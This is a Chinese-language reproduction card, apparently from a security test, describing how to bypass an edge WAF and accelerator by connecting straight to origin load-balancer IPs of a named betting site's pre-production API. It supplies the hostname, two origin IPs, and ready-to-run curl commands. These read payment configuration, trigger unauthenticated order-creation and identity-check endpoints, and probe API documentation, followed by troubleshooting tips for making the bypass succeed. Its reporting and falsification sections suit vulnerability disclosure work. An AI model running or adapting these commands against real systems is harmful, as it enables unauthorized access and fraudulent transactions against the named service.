# 预发 API 边缘策略绕过（GA/modsecurity → ELB 源站直连）复现卡

## 1. 原理与适用面
- 目标形态：`pre-<业务>-api.<品牌>.<tld>` 这类**预发/测试** API 子域。
- 架构：DNS → AWS Global Accelerator（任播 IP）→ modsecurity（或同类边缘 WAF/网关）→ AWS ELB（预发）。
  边缘层对**任意路径**统一返回一个定制错误信封（本例 403 + 107B `{"result":500,"info":"The system is busy, please try again later.","data":null,"arrs":null,"success":false}`），
  看上去像"站点关闭/维护"，实为**边缘策略**，与后端是否可达无关。
- 关键点：ELB 是公网可达的，且其安全组/监听只认 Host+SNI，不校验来源。
  因此把域名解析钉到 ELB 源站 IP，流量就**完全跳过 GA 与 modsecurity**，直接落到后端应用。
- 判据：同一 URL、同一 UA，走 GA 是固定 403/固定字节；直连源站 IP 变成 200 + 真实业务 JSON。

## 2. 前置
1. 零凭据：不需要 Cookie / Authorization / 签名头（token/time/r 之类一概不用）。
2. 已获得预发 ELB 源站 IP。获取路径：
   - `dig +short <host>` / `dig CNAME` → `*.awsglobalaccelerator.com`；
   - GA 背后的 ELB 名称（`*.<region>.elb.amazonaws.com`）可从证书 SAN、DNS 历史、被动 DNS、证书透明度日志取得；
   - 对该 ELB 名称解析或对其归属段做全端口/443 扫描，得到 1~N 个 ELB 公网 IP（本例两个：`63.189.27.102`、`3.127.122.185`）。
3. 执行机可直连 443；**必须 `--noproxy '*'`**（或 unset HTTP(S)_PROXY）。带系统代理时 `--resolve` 会失效、请求回到边缘，得到 403 假阴性——这是本类测试最常见的误判来源。

## 3. 分步复现
```bash
HOST=pre-casino-api.bangbet.com
ORIGIN=63.189.27.102          # 第二个源站：3.127.122.185
OPTS="-sk --noproxy '*' --resolve $HOST:443:$ORIGIN"

# ① 基线：边缘层固定 403（所有路径都一样，含不存在的路径，说明是边缘不是应用）
curl -sk -o /dev/null -w '%{http_code} %{size_download}\n' https://$HOST/api/payments/paystack/deposit/ussds
#   → 403 107B  {"result":500,"info":"The system is busy, please try again later.",...}

# ② 绕过后同一路径拿到真实业务配置（读面，零风险）
curl $OPTS https://$HOST/api/payments/paystack/deposit/ussds
#   → 200 159B {"result":1,"data":[{"bankName":"Guaranty Trust Bank","type":"737"},
#                                  {"bankName":"United Bank For Africa","type":"919"}]}

# ③ 写面/业务逻辑：空体即生效（每个端点只打一次，不要连续下单）
curl $OPTS -H 'Content-Type: application/json' -d '{}' \
     https://$HOST/api/payments/mpesa/onlinePay/minimpesa
#   → 200 {"result":1,"info":null,"data":{"orderNo":"<uuid>"},"arrs":null,"success":true}

curl $OPTS -H 'Content-Type: application/json' -d '{}' \
     https://$HOST/api/center/checkNinInfo
#   → 200 {"result":1,"info":null,"data":null,"arrs":null,"success":true}

# ④ 文档面探测（只探静态壳，避免对 api-docs 做高频猜路径）
for p in /doc.html /swagger-ui.html /v2/api-docs /v3/api-docs /v2/api-docs-ext; do
  printf '%-20s ' "$p"; curl $OPTS -o /dev/null -w '%{http_code} %{size_download}\n' "https://$HOST$p"
done
#   → /doc.html 200 1495B（knife4j 壳）、/swagger-ui.html 200 3318B；
#     /v2/api-docs、/v3/api-docs、/v2/api-docs-ext 均原生 404

# ⑤ 阴性对照（必做）
curl $OPTS -o /dev/null -w '%{http_code} %{size_download}\n' https://$HOST/api/zzz_nonexistent_9912
#   → 404 145B：{"timestamp":"...","status":404,"error":"Not Found","message":"No message available","path":"..."}
#     原生 Spring 错误体 = 应用真实在跑，且没有通配回显；上一步的 200 是真实 mapping
curl $OPTS -H 'Content-Type: application/json' -d '{}' \
     https://$HOST/api/center/user/getUserInfo
#   → 200 76B {"result":0,"info":"403 Forbidden."} —— 同一应用里别的接口有鉴权，说明 ③ 的放行是接口级缺失而非全站裸奔
```

## 4. 判据汇总
| 现象 | 结论 |
|---|---|
| 走 GA：任意路径 403 + 固定体积（如 107B）+ 定制信封 | 边缘策略在拦，不是服务下线 |
| 直连 ELB IP：同 URL 200 + 真实业务 JSON | 边缘已被绕过，请求直达预发后端 |
| 直连随机路径：原生 Spring 404（带 timestamp/path） | 排除通配回显与代理伪造，确认上面 200 真实 |
| 直连需要鉴权的接口返回 `{"result":0,"info":"403 Forbidden."}` | 应用鉴权链正常，问题定位到具体接口缺鉴权 |

## 5. 影响界定（写报告时别夸大）
- 命中体是**预发环境**：ELB 上生产 vhost 不命中，生产链路未受影响。
- 真正成立的是两点：
  1) 边缘访问控制/WAF 可被"源站 IP 直连"整体绕过——这类预发/影子环境只要有公网 ELB，WA F 就是装饰；
  2) 预发业务逻辑（下单、支付渠道配置、实名/NIN 校验、knife4j 文档壳）对任意匿名者开放，便于攻击者摸清生产接口契约与字段。
- 同族参考：生产 `casino-api.<品牌>.<tld>` 上的 `/api/payments/*` 存在同批接口缺鉴权（kb code=`bangbet-casino-api-payments-5-endpoints-unauth`），两条互证"支付面鉴权靠边缘兜底"的设计缺陷。

## 6. 失败时的常见原因
1. **没加 `--noproxy '*'`** → 请求走代理回到 GA，永远 403。先用 `curl -v` 看实际连接 IP。
2. `--resolve` 拼错（端口写成 80、IP 用了 GA 的任播地址而非 ELB 源站）→ 仍是边缘响应。
3. 源站 IP 过期（ELB 扩缩容换 IP）：重新解析 ELB 名称拿新 IP；两个 IP 都试。
4. SNI 与 Host 不一致（用 IP 直连但不带 Host/SNI）→ ELB 默认 vhost 回 404/421，看起来像"没绕过"。
5. 只测了一条路径就下结论：边缘是**全路径**固定响应，必须"同路径 GA vs 源站"对照才有说服力。
6. 把 200 当成漏洞而不做阴性对照：先打随机路径确认是原生 404，否则可能只是通配/错误页。

## 7. 证伪条件
- 直连源站 IP 且携带 `Host: <该子域>` 时，返回与 GA 完全相同的 403/107B → 边缘策略不在 GA 上，绕过不成立。
- 上面所有 200 都出现在随机路径上 → 是通配回显，不成立。